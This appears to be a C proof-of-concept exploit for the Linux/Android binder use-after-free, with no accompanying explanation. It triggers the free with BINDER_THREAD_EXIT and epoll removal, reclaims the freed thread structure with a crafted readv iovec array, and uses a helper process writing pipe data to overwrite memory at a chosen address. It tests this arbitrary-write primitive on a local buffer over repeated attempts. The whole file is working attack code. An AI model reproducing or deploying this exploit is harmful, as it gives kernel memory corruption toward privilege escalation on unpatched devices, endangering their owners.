#define _GNU_SOURCE
#include <time.h>
#include <sys/wait.h>
#include <sys/uio.h>
#include <fcntl.h>
#include <sys/epoll.h>
#include <sys/ioctl.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <errno.h>
#include <sched.h>
#include <signal.h>
#define BINDER_THREAD_EXIT 0x40046208ul
#define BINDER_SET_MAX_THREADS 0x40046205ul
#define BINDER_THREAD_SZ 0x134
#define WAITQUEUE_OFFSET 0x50
#define IOVEC_ARRAY_SZ (BINDER_THREAD_SZ/8)
#define IOVEC_INDX_FOR_WQ (WAITQUEUE_OFFSET/8)
#define PAGE 0x1000ul
static void pin_cpu(int c){unsigned long m=1UL<<c;syscall(__NR_sched_setaffinity,0,sizeof(m),&m);}
static unsigned long testDatum;
static unsigned char targetBuf[64];
static int clobber_data(unsigned long payloadAddress,const void*payload,unsigned long payloadLength){
    int binder_fd=open("/dev/binder",O_RDONLY);if(binder_fd<0)return 0;
    int epfd=epoll_create(1000);struct epoll_event event={.events=EPOLLIN};
    int mt=2;ioctl(binder_fd,BINDER_SET_MAX_THREADS,&mt);
    epoll_ctl(epfd,EPOLL_CTL_ADD,binder_fd,&event);
    unsigned long preUafBytes=12,clobberSize=16;
    testDatum=0;unsigned long testValue=0xABCD5678ul;
    char*dummy=calloc(1,PAGE);
    struct iovec iov[IOVEC_ARRAY_SZ];memset(iov,0,sizeof(iov));
    // iov[8],[9],[10] stay {NULL,0}: skipped with ret==0 so readv BLOCKS at iov[11]
    iov[11].iov_base=dummy;iov[11].iov_len=preUafBytes+clobberSize; //28
    iov[12].iov_base=dummy;iov[12].iov_len=payloadLength;
    iov[13].iov_base=dummy;iov[13].iov_len=4;
    int pipefd[2];pipe(pipefd);
    fcntl(pipefd[0],F_SETPIPE_SZ,2*PAGE);fcntl(pipefd[1],F_SETPIPE_SZ,2*PAGE);
    int sigfd[2];pipe(sigfd);int goPipe[2];pipe(goPipe);
    unsigned char clobber[16];
    memcpy(clobber+0,&payloadAddress,4);memcpy(clobber+4,&payloadLength,4);
    unsigned long testAddr=(unsigned long)&testDatum,testLen=4;
    memcpy(clobber+8,&testAddr,4);memcpy(clobber+12,&testLen,4);
    // helper data: [12 pad][16 clobber][payload][4 canary]  (consumed by iov11,12,13)
    unsigned long helperTotal=preUafBytes+clobberSize+payloadLength+4;
    unsigned char*helperBuf=calloc(1,helperTotal);
    unsigned long pos=preUafBytes;
    memcpy(helperBuf+pos,clobber,clobberSize);pos+=clobberSize;
    memcpy(helperBuf+pos,payload,payloadLength);pos+=payloadLength;
    memcpy(helperBuf+pos,&testValue,4);
    pid_t helper=fork();
    if(helper==0){pin_cpu(0);prctl(PR_SET_PDEATHSIG,9);
        close(pipefd[0]);close(sigfd[0]);close(sigfd[1]);close(goPipe[1]);
        char g;read(goPipe[0],&g,1);close(goPipe[0]);
        ssize_t w=write(pipefd[1],helperBuf,helperTotal);
        fprintf(stderr,"  [helper] wrote %zd/%lu\n",w,helperTotal);
        close(pipefd[1]);_exit(0);}
    pid_t child=fork();
    if(child==0){pin_cpu(0);prctl(PR_SET_PDEATHSIG,9);
        close(pipefd[0]);close(pipefd[1]);close(sigfd[1]);close(goPipe[0]);
        char s;read(sigfd[0],&s,1);close(sigfd[0]);
        usleep(30000);
        fprintf(stderr,"  [child] firing UAF\n");
        epoll_ctl(epfd,EPOLL_CTL_DEL,binder_fd,&event);
        write(goPipe[1],"G",1);close(goPipe[1]);_exit(0);}
    close(pipefd[1]);close(sigfd[0]);close(goPipe[0]);close(goPipe[1]);
    pin_cpu(0);
    ioctl(binder_fd,BINDER_THREAD_EXIT,NULL);
    write(sigfd[1],"X",1);close(sigfd[1]);
    fprintf(stderr,"  [parent] readv (empty pipe, should block at iov11)\n");
    alarm(8);
    ssize_t rv=readv(pipefd[0],iov,IOVEC_ARRAY_SZ);
    alarm(0);
    fprintf(stderr,"  [parent] readv rv=%zd errno=%d datum=0x%08lx target=%.8s\n",rv,errno,testDatum,targetBuf);
    close(pipefd[0]);int st;waitpid(helper,&st,0);waitpid(child,&st,0);
    close(binder_fd);close(epfd);free(dummy);free(helperBuf);
    return testDatum==testValue;
}
int main(void){setvbuf(stderr,NULL,_IONBF,0);signal(SIGPIPE,SIG_IGN);
    int succ=0;
    for(int i=0;i<10;i++){fprintf(stderr,"=== attempt %d ===\n",i+1);
        memset(targetBuf,0,sizeof(targetBuf));
        int ok=clobber_data((unsigned long)targetBuf,"HELLO",5);
        fprintf(stderr,"attempt %d ok=%d target=%.8s\n",i+1,ok,targetBuf);
        if(ok){succ++;if(succ>=3)break;}}
    fprintf(stderr,"successes=%d\n",succ);return 0;}